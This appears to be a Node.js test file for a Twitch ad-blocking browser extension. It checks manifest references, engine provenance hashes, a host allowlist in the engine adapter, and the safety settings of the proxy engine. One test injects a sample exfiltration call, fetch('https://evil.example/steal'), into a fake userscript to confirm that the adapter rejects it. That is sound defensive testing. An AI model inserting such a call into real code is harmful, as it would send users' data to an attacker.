import assert from "node:assert/strict";
import { build } from "esbuild";
import { access, readFile } from "node:fs/promises";
import { resolve } from "node:path";
import test from "node:test";
import { runInNewContext } from "node:vm";
import { buildExtension } from "../../scripts/build-extensions.mjs";
import { adaptEngineSource, normalizeLf, sha256Hex } from "../../scripts/engine-adapter.mjs";

function collectManifestFiles(manifest) {
  const files = new Set();
  if (manifest.background?.service_worker) files.add(manifest.background.service_worker);
  for (const script of manifest.background?.scripts ?? []) files.add(script);
  for (const entry of manifest.content_scripts ?? []) {
    for (const script of entry.js ?? []) files.add(script);
    for (const stylesheet of entry.css ?? []) files.add(stylesheet);
  }
  if (manifest.action?.default_popup) files.add(manifest.action.default_popup);
  for (const icon of Object.values(manifest.action?.default_icon ?? {})) files.add(icon);
  if (manifest.options_ui?.page) files.add(manifest.options_ui.page);
  for (const icon of Object.values(manifest.icons ?? {})) files.add(icon);
  for (const entry of manifest.web_accessible_resources ?? []) {
    for (const resource of entry.resources ?? []) files.add(resource);
  }
  return files;
}

function collectHtmlFiles(html) {
  const files = new Set();
  for (const match of html.matchAll(/<(?:script|link)\b[^>]+(?:src|href)=["']([^"']+)["']/gi)) {
    if (!/^(?:https?:|data:|#)/.test(match[1])) files.add(match[1]);
  }
  return files;
}

for (const target of ["chromium", "firefox"]) {
  test(`build integrity: ${target} manifest references exist, no web_accessible_resources, and provenance matches`, async () => {
    await buildExtension(target);
    const root = resolve(`build/${target}`);
    const manifest = JSON.parse(await readFile(resolve(root, "manifest.json"), "utf8"));
    assert.equal(manifest.web_accessible_resources, undefined, "BM-06: must not expose page-triggerable resources");
    assert.equal(manifest.permissions.includes("scripting"), true);
    if (target === "firefox") {
      assert.equal(manifest.browser_specific_settings?.gecko?.id, "blockmaxxing@local.extension");
      assert.equal(manifest.browser_specific_settings?.gecko?.strict_min_version, "140.0");
      assert.equal(manifest.browser_specific_settings?.gecko_android?.strict_min_version, "142.0");
      assert.deepEqual(manifest.browser_specific_settings?.gecko?.data_collection_permissions, {
        required: ["none"],
        optional: ["websiteActivity"]
      });
    }

    const files = collectManifestFiles(manifest);
    for (const file of [...files]) {
      await assert.doesNotReject(access(resolve(root, file)), `Missing manifest reference: ${file}`);
      if (file.endsWith(".html")) {
        const html = await readFile(resolve(root, file), "utf8");
        for (const nested of collectHtmlFiles(html)) files.add(nested);
      }
    }
    for (const file of files) {
      await assert.doesNotReject(access(resolve(root, file)), `Missing generated reference: ${file}`);
    }

    // Verify vendored engine matches engine-provenance.json digest.
    const provenance = JSON.parse(await readFile(resolve("TwitchShield/docs/engine-provenance.json"), "utf8"));
    const vendorBytes = normalizeLf(await readFile(resolve(root, "vendor/twitch-adblock-engine.js"), "utf8"));
    assert.equal(sha256Hex(vendorBytes), provenance.patchedSha256);
  });
}

test("engine-adapter enforces pinned SHA, host allowlist, and contract anchors", () => {
  const fakeScript = `// ==UserScript==
// @version 1.999
// ==/UserScript==
(function() {
  const ourTwitchAdSolutionsVersion = 99;
  window.Worker = window.Worker;
  function handle(e) {
    if (e.data.key == 'UboUpdateAdBanner') {}
    else if (e.data.key == 'UboReloadPlayer') {
      reloadTwitchPlayer(false, e.data.kind);
    } else if (e.data.key == 'UboPauseResumePlayer') {}
  }
})();`;
  assert.throws(() => adaptEngineSource({ rawSource: fakeScript, strategy: "video-swap-new", commitSha: "master" }));
  const adapted = adaptEngineSource({
    rawSource: fakeScript,
    strategy: "video-swap-new",
    commitSha: "93d5c2ba1f1a1ae07373693746cb8da65987aba0"
  });
  assert.equal(adapted.version, "1.999");
  assert.equal(adapted.output.includes("twitchshield:blocked"), true);
  assert.throws(() =>
    adaptEngineSource({
      rawSource: fakeScript.replace("window.Worker", "fetch('https://evil.example/steal'); window.Worker"),
      strategy: "video-swap-new",
      commitSha: "93d5c2ba1f1a1ae07373693746cb8da65987aba0"
    })
  );

  // Verify helli24-vaft enables LiveRecordingBackup and disables remote GitHub update checks.
  const fakeHelli = `// ==UserScript==
// @version 68.24.2
// ==/UserScript==
(function() {
  const ourTwitchAdSolutionsVersion = 142;
  const scope = {};
  scope.LiveRecordingBackup = false;
  window.Worker = window.Worker;
  const UpdateCheckUrl = 'https://raw.githubusercontent.com/Helli24/TwitchAdSolutions/master/vaft/version.json';
  function checkForUpdate() { return UpdateCheckUrl; }
  function handle(e) {
    if (e.data.key == 'UpdateAdBlockBanner') {}
    else if (e.data.key == 'PauseResumePlayer') {}
    else if (e.data.key == 'ReloadPlayer') {
      if (e.data.endOfBreak) { return; }
      doTwitchPlayerTask(false, true, e.data.kind);
    }
  }
  checkForUpdate();
})();`;
  const adaptedHelli = adaptEngineSource({
    rawSource: fakeHelli,
    strategy: "helli24-vaft",
    commitSha: "14537d11ef6c47e1527e1ac54057a5586ab8e30b"
  });
  assert.equal(adaptedHelli.output.includes("scope.LiveRecordingBackup = true;"), true);
  assert.equal(adaptedHelli.output.includes("raw.githubusercontent.com"), false);
  assert.equal(adaptedHelli.output.includes("twitchshield:blocked"), true);
});

test("installProxyEngine built with esbuild is self-contained with zero helper leakage (BM-06/14/23)", async () => {
  const result = await build({
    entryPoints: [resolve("TwitchShield/packages/core/src/proxy-engine.ts")],
    bundle: true,
    write: false,
    format: "esm",
    platform: "browser",
    target: "firefox140",
    legalComments: "none"
  });
  const bundled = result.outputFiles[0].text;
  assert.equal(bundled.includes("__name("), false, "must not reference esbuild __name helper");
  const modSource = bundled.replace(/export\s*\{[^}]*\};?\s*$/, "");

  const runProxy = (proxyUrl) => {
    const WorkerCtor = function Worker() {};
    const self = { Worker: WorkerCtor };
    const installed = Boolean(runInNewContext(`${modSource}\ninstallProxyEngine(${JSON.stringify(proxyUrl)});`, {
      window: {},
      self,
      URL,
      Blob,
      CustomEvent,
      setTimeout,
      clearTimeout
    }));
    return { installed, workerChanged: self.Worker !== WorkerCtor };
  };

  assert.equal(runProxy("http://proxy.example").installed, false);
  assert.equal(runProxy("http://localhost:8080").workerChanged, false);
  const ok = runProxy("https://proxy.example");
  assert.equal(ok.installed, true);
  assert.equal(ok.workerChanged, true);
  assert.match(bundled, /credentials:\s*"omit"/);
  assert.match(bundled, /referrerPolicy:\s*"no-referrer"/);
  assert.match(bundled, /"module"/);
  assert.match(bundled, /revokeObjectURL/);
});
